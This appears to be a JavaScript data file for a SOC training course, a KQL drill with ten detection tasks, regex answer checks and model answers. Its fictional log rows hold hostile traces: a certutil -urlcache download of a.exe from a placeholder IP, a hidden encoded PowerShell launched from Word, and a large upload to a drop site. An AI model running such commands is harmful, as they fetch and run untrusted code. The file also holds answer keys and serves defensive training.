/* Course 7 — KQL drill (practice). The academy cannot execute KQL: answers are checked for the operators and columns a correct query needs, and a model answer is shown. Fictional data. */
window.SOC = window.SOC || {};
(function (S) {
  S.exams = S.exams || {};
  S.exams.c7 = { kind: "record", practice: ["kql-01"],
    intro: "The real C7 assessment needs a live KQL environment and a Sentinel incident, so it is done in your own workspace (or the Microsoft Learn fallback) and recorded below. The drill here rehearses the ten-task half against fictional table extracts; your queries are <b>structure-checked, not executed</b>, so run them on the Azure Data Explorer help cluster or in your workspace to confirm they work." };

  const sch = (n, cols, rows) => ({ n, lines: ["columns: " + cols, ...rows] });
  S.labs.push({ id: "kql-01", area: "siem", after: "c7", title: "KQL drill: ten tasks against Sentinel-style tables", mins: 60, noVerdict: true,
    brief: `<p><b>Drill</b> · Ten tasks, written as KQL, against the Sentinel tables in the evidence pane (schemas and sample rows from a fictional tenant, 5 Dec 2026). Time yourself: the real assessment gives 60 minutes for ten tasks plus an incident.</p><p>Each answer is checked for the operators, filters and columns a correct query needs; the model answer is shown after you submit. <b>Run your queries for real</b> on the free help cluster or in your workspace. In the write-up, note for three of your queries what makes them fire falsely — that is your query-library assignment.</p>`,
    artifacts: [
      sch("SecurityEvent", "TimeGenerated, Computer, EventID, Account, TargetUserName, IpAddress, LogonType, NewProcessName, ParentProcessName, CommandLine, SubjectUserName", [
        "2026-12-05T02:20:41Z  CV-WEB01  4624  CV\\svc_web  svc_web  203.0.113.77  3  -  -  -  -",
        "2026-12-05T02:22:05Z  CV-WEB01  4688  CV\\svc_web  -  -  -  C:\\Windows\\System32\\certutil.exe  C:\\Windows\\System32\\cmd.exe  certutil -urlcache -split -f http://203.0.113.77/a.exe C:\\ProgramData\\a.exe  svc_web",
        "2026-12-05T02:10:00Z  CV-WEB01  4625  -  administrator  203.0.113.77  3  -  -  -  -",
        "2026-12-05T04:02:11Z  CV-DB01  1102  -  -  -  -  -  -  -  svc_web"]),
      sch("SigninLogs", "TimeGenerated, UserPrincipalName, ResultType, IPAddress, Location, AppDisplayName, ConditionalAccessStatus, DeviceDetail (dynamic), LocationDetails (dynamic)", [
        "2026-12-05T08:19:27Z  s.mendes@cv-corp.example  0  203.0.113.90  NL  OfficeHome  success  {\"operatingSystem\":\"Windows 10\",\"browser\":\"Chrome 131\"}",
        "2026-12-05T07:02:10Z  s.mendes@cv-corp.example  0  10.20.4.58  GB  Outlook  success  {\"operatingSystem\":\"Windows 11\"}",
        "2026-12-05T06:40:01Z  a.lee@cv-corp.example  50126  198.51.100.140  US  Azure Portal  notApplied  {}"]),
      sch("DeviceProcessEvents", "TimeGenerated, DeviceName, AccountName, FileName, FolderPath, ProcessCommandLine, InitiatingProcessFileName, InitiatingProcessCommandLine, SHA256", [
        "2026-12-04T09:15:40Z  CV-SAL-WS02  r.diaz  powershell.exe  C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\  powershell -nop -w hidden -enc SQBFAFgA…  winword.exe  \"WINWORD.EXE\" /n Q4_Commission_Review.docm"]),
      sch("DeviceNetworkEvents", "TimeGenerated, DeviceName, RemoteIP, RemotePort, RemoteUrl, RemoteIPType, InitiatingProcessFileName, ActionType", [
        "2026-12-05T02:32:00Z  CV-WEB01  192.0.2.140  443  api.cdn-health.example  Public  a.exe  ConnectionSuccess"]),
      sch("CommonSecurityLog", "TimeGenerated, DeviceVendor, SourceIP, DestinationIP, DestinationPort, DeviceAction, SentBytes, ReceivedBytes, RequestURL", [
        "2026-12-05T03:44:09Z  ProxyVendor  10.20.0.80  203.0.113.200  443  allowed  84213440  9114  https://files.drop-store.example/upload"])],
    qs: [
      { id: "k1", q: "1. SecurityEvent: count failed logons (4625) per IpAddress in the last 24 hours, highest first.", type: "code",
        checks: [["securityevent", "starts from SecurityEvent"], ["ago\\(\\s*(24h|1d)\\s*\\)", "filters the last 24 h with ago()"], ["eventid\\s*==\\s*4625", "EventID == 4625"], ["summarize\\s+(\\w+\\s*=\\s*)?count\\(\\)", "summarize count()"], ["by\\s+ipaddress", "by IpAddress"], ["sort by|order by|top\\s+\\d+", "sorts descending"]],
        model: "SecurityEvent | where TimeGenerated > ago(24h) and EventID == 4625 | summarize Fails = count() by IpAddress | sort by Fails desc", why: "The KQL form of the first query you write on any shift." },
      { id: "k2", q: "2. SecurityEvent: show process creations (4688) whose CommandLine contains certutil with -urlcache, projecting time, computer, account and command line.", type: "code",
        checks: [["eventid\\s*==\\s*4688", "EventID == 4688"], ["commandline\\s+(has|contains|has_all)", "filters CommandLine with has/contains"], ["certutil", "matches certutil"], ["urlcache", "matches -urlcache"], ["project", "projects columns"], ["computer", "includes Computer"]],
        model: "SecurityEvent | where EventID == 4688 | where CommandLine has \"certutil\" and CommandLine has \"urlcache\" | project TimeGenerated, Computer, Account, CommandLine", why: "certutil -urlcache is a classic LOLBin download." },
      { id: "k3", q: "3. SigninLogs: successful sign-ins (ResultType \"0\") per user with the number of distinct countries in the last 7 days; keep users with more than one country.", type: "code",
        checks: [["signinlogs", "uses SigninLogs"], ["ago\\(\\s*7d\\s*\\)", "last 7 days"], ["resulttype\\s*==\\s*\"?0\"?", "ResultType == \"0\""], ["dcount\\(\\s*location", "dcount(Location)"], ["by\\s+userprincipalname", "by UserPrincipalName"], ["where\\s+\\w+\\s*>\\s*1", "keeps > 1"]],
        model: "SigninLogs | where TimeGenerated > ago(7d) and ResultType == \"0\" | summarize Countries = dcount(Location), Where = make_set(Location) by UserPrincipalName | where Countries > 1", why: "Impossible-travel style triage; VPNs make it noisy." },
      { id: "k4", q: "4. SigninLogs: extract the operating system from DeviceDetail as a column OS and count sign-ins by OS.", type: "code",
        checks: [["extend", "uses extend"], ["tostring\\(\\s*devicedetail\\.operatingsystem|devicedetail\\[.operatingsystem.\\]", "reads DeviceDetail.operatingSystem with tostring()"], ["summarize", "summarizes"], ["by\\s+os", "by OS"]],
        model: "SigninLogs | extend OS = tostring(DeviceDetail.operatingSystem) | summarize count() by OS", why: "Dynamic columns need dot-notation and a cast." },
      { id: "k5", q: "5. DeviceProcessEvents: Office applications (winword, excel, powerpnt) starting powershell.exe or cmd.exe.", type: "code",
        checks: [["deviceprocessevents", "uses DeviceProcessEvents"], ["initiatingprocessfilename\\s+in~?", "filters InitiatingProcessFileName with in / in~"], ["winword", "includes winword.exe"], ["excel", "includes excel.exe"], ["filename\\s+in~?", "filters FileName with in / in~"], ["powershell", "includes powershell.exe"]],
        model: "DeviceProcessEvents | where InitiatingProcessFileName in~ (\"winword.exe\",\"excel.exe\",\"powerpnt.exe\") | where FileName in~ (\"powershell.exe\",\"cmd.exe\") | project TimeGenerated, DeviceName, AccountName, InitiatingProcessFileName, ProcessCommandLine", why: "in~ is the case-insensitive list match." },
      { id: "k6", q: "6. DeviceNetworkEvents: for each device and initiating process, count successful connections to public IPs where the process is not a browser (chrome, msedge, firefox).", type: "code",
        checks: [["devicenetworkevents", "uses DeviceNetworkEvents"], ["remoteiptype\\s*==\\s*\"public\"|ipv4_is_private", "restricts to public IPs"], ["!in~?|not\\s*\\(", "excludes browsers with !in / not()"], ["chrome", "lists chrome"], ["summarize\\s+(\\w+\\s*=\\s*)?count\\(\\)", "summarize count()"], ["by\\s+devicename\\s*,\\s*initiatingprocessfilename", "by DeviceName, InitiatingProcessFileName"]],
        model: "DeviceNetworkEvents | where ActionType == \"ConnectionSuccess\" and RemoteIPType == \"Public\" | where InitiatingProcessFileName !in~ (\"chrome.exe\",\"msedge.exe\",\"firefox.exe\") | summarize Connections = count() by DeviceName, InitiatingProcessFileName | sort by Connections desc", why: "Non-browser processes talking to the internet are worth stacking." },
      { id: "k7", q: "7. CommonSecurityLog: total SentBytes per SourceIP and DestinationIP over the last day; show the top 10 senders.", type: "code",
        checks: [["commonsecuritylog", "uses CommonSecurityLog"], ["ago\\(\\s*(1d|24h)\\s*\\)", "last day"], ["sum\\(\\s*sentbytes", "sum(SentBytes)"], ["by\\s+sourceip\\s*,\\s*destinationip", "by SourceIP, DestinationIP"], ["top\\s+10|take\\s+10|limit\\s+10", "top 10"]],
        model: "CommonSecurityLog | where TimeGenerated > ago(1d) | summarize Sent = sum(SentBytes) by SourceIP, DestinationIP | top 10 by Sent", why: "Upload outliers — exfiltration leads." },
      { id: "k8", q: "8. Use let to define the IPs with more than 20 failed logons (4625) in the last day, then return successful logons (4624) from those IPs.", type: "code",
        checks: [["let\\s+\\w+\\s*=", "uses let"], ["4625", "builds the failure set from 4625"], ["> ?20", "applies > 20"], ["4624", "looks for 4624"], ["join|in\\s*\\(\\s*\\w+|in\\s+\\(", "joins or uses in() against the set"], ["ipaddress", "matches on IpAddress"]],
        model: "let bad = SecurityEvent | where TimeGenerated > ago(1d) and EventID == 4625 | summarize Fails = count() by IpAddress | where Fails > 20 | project IpAddress;\nSecurityEvent | where TimeGenerated > ago(1d) and EventID == 4624 and IpAddress in (bad) | project TimeGenerated, Computer, TargetUserName, IpAddress, LogonType", why: "Failure-then-success is the brute-force question that matters." },
      { id: "k9", q: "9. Count 4625 failures per hour for the last 24 hours and render a time chart.", type: "code",
        checks: [["4625", "filters 4625"], ["bin\\(\\s*timegenerated\\s*,\\s*1h\\s*\\)", "bins by 1 hour"], ["summarize", "summarizes"], ["render\\s+timechart", "renders a timechart"]],
        model: "SecurityEvent | where TimeGenerated > ago(24h) and EventID == 4625 | summarize count() by bin(TimeGenerated, 1h) | render timechart", why: "bin() is KQL's span=." },
      { id: "k10", q: "10. Find security-log clearing (1102) and also System-log clearing recorded as Event 104 in the Event table, in one result with union.", type: "code",
        checks: [["union", "uses union"], ["securityevent", "includes SecurityEvent"], ["\\bevent\\b", "includes the Event table"], ["1102", "filters 1102"], ["104", "filters 104"]],
        model: "union (SecurityEvent | where EventID == 1102 | project TimeGenerated, Computer, Source = \"Security log cleared\"), (Event | where EventLog == \"System\" and EventID == 104 | project TimeGenerated, Computer, Source = \"System log cleared\")", why: "Anti-forensics on either log should alert." }],
    key: [{ a: "SecurityEvent", m: "1102", why: "The log-clearing row in the sample" }, { a: "SigninLogs", m: "203\\.0\\.113\\.90", why: "The unfamiliar-location sign-in" }, { a: "CommonSecurityLog", m: "84213440", why: "The upload outlier" }],
    verdict: "tp", sev: "high", esc: true, iocs: { good: [], bad: [] }, ents: ["SecurityEvent", "SigninLogs"],
    model: `<p>Model answers are shown under each task. The write-up for this drill is your query-library note, e.g.:</p><p><b>k1 failures per IP</b> — detects brute force and spray sources. Fires falsely on scanners, stale saved credentials (services, mapped drives) and NAT gateways that hide many users behind one IP; tune with a watchlist of approved scanners and by excluding known service accounts only after fixing them.<br><b>k3 multi-country sign-ins</b> — detects stolen-credential use. Fires falsely on VPN egress in other countries, mobile carriers and travel; enrich with known VPN ranges and device compliance.<br><b>k6 non-browser public connections</b> — detects implants and LOLBins talking out. Fires falsely on updaters, Teams, OneDrive, security agents; maintain an allowlist of signed known agents.</p>`,
    pitfalls: "Using = instead of == (KQL comparison is ==); comparing ResultType to the number 0 (it is a string); forgetting tostring() on dynamic columns; using contains everywhere (slow) when has works; join without stating kind." });
})(window.SOC);
